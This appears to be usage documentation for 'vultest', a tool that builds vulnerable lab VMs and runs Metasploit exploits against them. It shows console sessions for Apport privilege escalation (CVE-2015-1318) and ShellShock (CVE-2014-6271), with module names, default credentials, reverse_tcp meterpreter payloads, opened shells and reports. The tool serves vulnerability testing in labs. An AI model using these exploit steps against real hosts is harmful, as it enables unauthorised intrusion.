There are two modes to execute: batch and interactive.


## Default Host configuration for vulnerable environments
* username: vagrant
* password: vagrant
* IP address: 192.168.177.177


## Batch execution

### Local attack, CVE-2014-1318 as an example(Attack Method: Metasploit)
```
❯ ./vultest --CVE CVE-2015-1318 --dir /Users/redsloop/SimpleVulenv --destroy yes  
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/



++++++++++++++++++++ Vulenv Part ++++++++++++++++++++
Vulnerability environment list
+--+-------------+
|id|vulenv name  |
+--+-------------+
|1 |CVE-2015-1318|
+--+-------------+
Select an id for testing vulnerability envrionment? CVE-2015-1318
Do you select a vagrant image in local? no
Do you select a vagrant image in Vagrant Cloud? no
[+] Startup

++++++++++++++++++++ Attack Part ++++++++++++++++++++
[*] Prepare for an attack envionment
If you start the attack, puress ENTER key
[*] Exploit attack
[+] auxiliary/scanner/ssh/ssh_login
[+] exploit/linux/local/apport_abrt_chroot_priv_esc
Result: Attack Succeed(See Report)

[*] Brake into target machine
meterpreter > ifconfig

Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 65536
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : 08:00:27:3e:b7:7c
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.0.2.15
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe3e:b77c
IPv6 Netmask : ffff:ffff:ffff:ffff::


Interface  3
============
Name         : eth1
Hardware MAC : 08:00:27:37:48:12
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 192.168.177.177
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe37:4812
IPv6 Netmask : ffff:ffff:ffff:ffff::

meterpreter > exit

++++++++++++++++++++ Report Part ++++++++++++++++++++
Vultest Report

  Vulnerable Environment

    Vulnerable Software
    ● OS Name: ubuntu
    ● OS Version: 14.04.1
    ● Kernel Version: 3.13.0-32-generic

    IP Infomation

      Interface: lo
      ● IPv4: 127.0.0.1/8
      ● IPv6: ::1/128

      Interface: eth0
      ● IPv4: 10.0.2.15/24
      ● IPv6: fe80::a00:27ff:fe3e:b77c/64

      Interface: eth1
      ● IPv4: 192.168.177.177/24
      ● IPv6: fe80::a00:27ff:fe37:4812/64

    Port
    ● 68/tcp(bootpc)
    ● 24409/tcp
    ● 56837/tcp
    ● 52777/tcp
    ● 5432/tcp(postgresql)
    ● 55553/tcp
    ● 22/tcp(ssh)
    ● 51619/tcp

    Services
    ● acpid
    ● apparmor
    ● atd
    ● cron
    ● friendly-recovery
    ● postgresql
    ● resolvconf
    ● rsyslog
    ● udev
    ● vboxadd
    ● vboxadd-service

  Attack Method

    Metasploit

      Module Name: auxiliary/scanner/ssh/ssh_login
      ● RHOSTS : 192.168.177.177
      ● USERNAME : vagrant
      ● PASSWORD : vagrant

      Module Name: exploit/linux/local/apport_abrt_chroot_priv_esc
      ● SESSION : 1
      ● PAYLOAD : linux/x64/meterpreter/reverse_tcp
      ● LHOST : 192.168.177.177

  Vulnerability

    CVE Description
    ┃  The crash reporting feature in Apport 2.13 through 2.17.x before 2.17.1 allows local users to gain privileges
    ┃  via a crafted usr/share/apport/apport file in a namespace (container).

    Affect Software Version(CPE)
    ● cpe:2.3:a:apport_project:apport:2.13:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.4:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.5:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.6:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.7:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.15:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.15.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.17:*:*:*:*:*:*:*

++++++++++++++++++++ Destroy Part ++++++++++++++++++++
Please select the environment you want to delete vulenv
[*] Destroy test_dir(/Users/redsloop/SimpleVulenv)
[+] Destroy the environment
```

### Remote attack, CVE-2014-6271 as an example(Attack Method: Metasploit)
```
❯ ./vultest --cve CVE-2014-6271 --dir $HOME/VultestEnv --attack_dir $HOME/VultestAttack --destroy yes
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


++++++++++++++++++++ Vulenv Part ++++++++++++++++++++
Vulnerability environment list
+--+---------------------------------+
|id|vulenv name                      |
+--+---------------------------------+
|1 |ShellShock(meterpreter)          |
|2 |ShellShock(shell)                |
|3 |CVE-2014-6271(yum install httpd) |
|4 |CVE-2014-6271(yum install latest)|
+--+---------------------------------+
Select an id for testing vulnerability envrionment? CVE-2014-6271(yum install latest)
Do you select a vagrant image in local? no
Do you select a vagrant image in Vagrant Cloud? no
[+] Startup
[+] Reload

++++++++++++++++++++ Attack Part ++++++++++++++++++++
[*] Prepare for an attack envionment
[+] Startup
If you start the attack, puress ENTER key
[*] Exploit attack
[+] exploit/multi/http/apache_mod_cgi_bash_env_exec
Result: Attack Succeed(See Report)

[*] Brake into target machine
meterpreter > ifconfig

Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 16436
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : 08:00:27:10:fe:e8
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.0.2.15
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe10:fee8
IPv6 Netmask : ffff:ffff:ffff:ffff::


Interface  3
============
Name         : eth1
Hardware MAC : 08:00:27:77:a2:3c
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 192.168.177.177
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe77:a23c
IPv6 Netmask : ffff:ffff:ffff:ffff::

meterpreter > exit

++++++++++++++++++++ Report Part ++++++++++++++++++++
Vultest Report

  Vulnerable Environment

    Vulnerable Software

    Operating System
    ● Name: centos
    ● Version: 6.5
    ● Kernel Version: 2.6.32-431.el6.x86_64

    Related Software
    ● gcc : 4.4.7-23.el6
    ● make : 1:3.81-23.el6
    ● pcre : 7.8-6.el6
    ● wget : 1.12-10.el6
    ● httpd : 2.2.15-69.el6.centos

    IP Infomation

      Interface: lo
      ● IPv4: 127.0.0.1/8
      ● IPv6: ::1/128

      Interface: eth0
      ● IPv4: 10.0.2.15/24
      ● IPv6: fe80::a00:27ff:fe10:fee8/64

      Interface: eth1
      ● IPv4: 192.168.177.177/24
      ● IPv6: fe80::a00:27ff:fe77:a23c/64

    Port
    ● 59018/udp
    ● 68/udp(bootpc)
    ● 80/tcp(http)
    ● 22/tcp(ssh)
    ● 25/tcp(smtp)

    Services
    ● auditd
    ● crond
    ● master
    ● rsyslogd
    ● openssh-daemon

  Attack Method

    Metasploit

      Module Name: exploit/multi/http/apache_mod_cgi_bash_env_exec
      ● RHOST : 192.168.177.177
      ● TARGETURI : http://192.168.177.177/cgi-bin/test.cgi
      ● PAYLOAD : linux/x86/meterpreter/reverse_tcp

  Vulnerability

    CVE Description
    ┃  GNU Bash through 4.3 processes trailing strings after function definitions in the values of environment
    ┃  variables, which allows remote attackers to execute arbitrary code via a crafted environment, as demonstrated
    ┃  by vectors involving the ForceCommand feature in OpenSSH sshd, the mod_cgi and mod_cgid modules in the
    ┃  Apache HTTP Server, scripts executed by unspecified DHCP clients, and other situations in which setting
    ┃  the environment occurs across a privilege boundary from Bash execution, aka
    ┃  “ShellShock.” NOTE: the original
    ┃  fix for this issue was incorrect; CVE-2014-7169 has been assigned to cover the vulnerability that is
    ┃  still present after the incorrect fix.

    Affect Software Version(CPE)
    ● cpe:2.3:a:gnu:bash:1.14.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.4:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.5:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.6:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.7:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.01:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.01.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.02:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.02.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.03:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.04:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:a:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:b:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.0.16:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.2.48:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.0:rc1:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.3:*:*:*:*:*:*:*

++++++++++++++++++++ Destroy Part ++++++++++++++++++++
Please select the environment you want to delete vulenv
[*] Destroy test_dir(/Users/redsloop/VultestEnv)
[+] Destroy the environment
```

***

## Interactive execution

## Launch vultest
```
❯ ./vultest                                                                                                                                                 
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


vultest >
```

### Remote attack, CVE-2014-6271 as an example
Before the test, you need to start a host to carry out an attack.
Currently, only Metasploit is supported as an attack tool.
We recommend Kali Linux, as a virtual machine if desired.

Let's say IP address of the attack host is 192.168.57.77.

```
❯ ./vultest                                                                                                                                          
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


vultest > set TESTDIR /Users/redsloop/ShellShock-vulenv
[*] testdir => /Users/redsloop/ShellShock-vulenv
vultest > set ATTACKHOST 192.168.57.77
[*] attackhost => 192.168.57.77
vultest > set ATTACKUSER root
[*] attackuser => root
vultest > set ATTACKPASSWD toor
[*] attackpasswd => toor
vultest > test CVE-2014-6271
Vulnerability environment list
+--+---------------------------------+
|id|vulenv name                      |
+--+---------------------------------+
|1 |ShellShock(meterpreter)          |
|2 |ShellShock(shell)                |
|3 |CVE-2014-6271(yum install httpd) |
|4 |CVE-2014-6271(yum install latest)|
+--+---------------------------------+
Select an id for testing vulnerability envrionment? ShellShock(meterpreter)
[*] Create vulnerability environment
Do you select a vagrant image in local? no
Do you select a vagrant image in Vagrant Cloud? no
[+] Start up
[+] Reload
CVE-2014-6271 > exploit
[+] Metasploit server
[*] Exploit attack
[+] exploit/multi/http/apache_mod_cgi_bash_env_exec
[*] Brake into target machine
meterpreter > ipconfig

Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 16436
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : 08:00:27:10:fe:e8
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.0.2.15
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe10:fee8
IPv6 Netmask : ffff:ffff:ffff:ffff::


Interface  3
============
Name         : eth1
Hardware MAC : 08:00:27:a1:ea:48
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 192.168.177.177
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fea1:ea48
IPv6 Netmask : ffff:ffff:ffff:ffff::

meterpreter > exit
```

### Local attack, CVE-2015-1318 as an example
```
❯ ./vultest                                                                                                                                                 
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


vultest > set TESTDIR /Users/redsloop/local-vulenv
[*] testdir => /Users/redsloop/local-vulenv
vultest > test CVE-2015-1318
Vulnerability environment list
+--+-------------+
|id|vulenv name  |
+--+-------------+
|1 |CVE-2015-1318|
+--+-------------+
Select an id for testing vulnerability envrionment? CVE-2015-1318
[*] Create vulnerability environment
Do you select a vagrant image in local? no
Do you select a vagrant image in Vagrant Cloud? no
[+] Start up
CVE-2015-1318 > exploit
[*] Change value of ATTACKHOST
[*] ATTACKHOST => 192.168.177.177
[*] Exploit attack
[+] auxiliary/scanner/ssh/ssh_login
[+] exploit/linux/local/apport_abrt_chroot_priv_esc
[*] Brake into target machine
meterpreter > ipconfig

Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 65536
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : 08:00:27:3e:b7:7c
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.0.2.15
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe3e:b77c
IPv6 Netmask : ffff:ffff:ffff:ffff::


Interface  3
============
Name         : eth1
Hardware MAC : 08:00:27:d4:c0:71
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 192.168.177.177
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fed4:c071
IPv6 Netmask : ffff:ffff:ffff:ffff::

meterpreter > exit
```

## Report the test
```
CVE-2014-6271 > report
Vultest Report

  Target Host

    Vulnerable Software
    ● bash : 4.3.20

    Operating System
    ● Name: centos
    ● Version: 6.5
    ● Kernel Version: 2.6.32-431.el6.x86_64

    Related Software
    ● gcc : 4.4.7-23.el6
    ● make : 3.81-23.el6
    ● pcre : 7.8-6.el6
    ● wget : 1.12-10.el6
    ● apache-httpd : 2.2.15

    IP Infomation

      Interface: lo
      ● IPv4: 127.0.0.1/8
      ● IPv6: ::1/128

      Interface: eth0
      ● IPv4: 10.0.2.15/24
      ● IPv6: fe80::a00:27ff:fe10:fee8/64

      Interface: eth1
      ● IPv4: 192.168.177.177/24
      ● IPv6: fe80::a00:27ff:fea1:ea48/64

    Port
    ● 68/udp(bootpc)
    ● 80/tcp(http)
    ● 22/tcp(ssh)
    ● 25/tcp(smtp)

    Services
    ● auditd
    ● crond
    ● master
    ● rsyslogd
    ● openssh-daemon

  Attack Method

      Module Name : exploit/multi/http/apache_mod_cgi_bash_env_exec
      ● RHOST : 192.168.177.177
      ● TARGETURI : http://192.168.177.177/cgi-bin/test.cgi
      ● PAYLOAD : linux/x86/meterpreter/reverse_tcp

  Vulnerability

    CVE Description
    ┃  GNU Bash through 4.3 processes trailing strings after function definitions in the values of environment
    ┃  variables, which allows remote attackers to execute arbitrary code via a crafted environment, as demonstrated
    ┃  by vectors involving the ForceCommand feature in OpenSSH sshd, the mod_cgi and mod_cgid modules in the
    ┃  Apache HTTP Server, scripts executed by unspecified DHCP clients, and other situations in which setting
    ┃  the environment occurs across a privilege boundary from Bash execution, aka
    ┃  “ShellShock.” NOTE: the original
    ┃  fix for this issue was incorrect; CVE-2014-7169 has been assigned to cover the vulnerability that is
    ┃  still present after the incorrect fix.

    Affect Software Version (CPE)
    ● cpe:2.3:a:gnu:bash:1.14.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.4:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.5:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.6:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:1.14.7:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.01:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.01.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.02:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.02.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.03:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.04:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:a:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:2.05:b:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.0.16:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:3.2.48:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.0:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.0:rc1:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:gnu:bash:4.3:*:*:*:*:*:*:*
```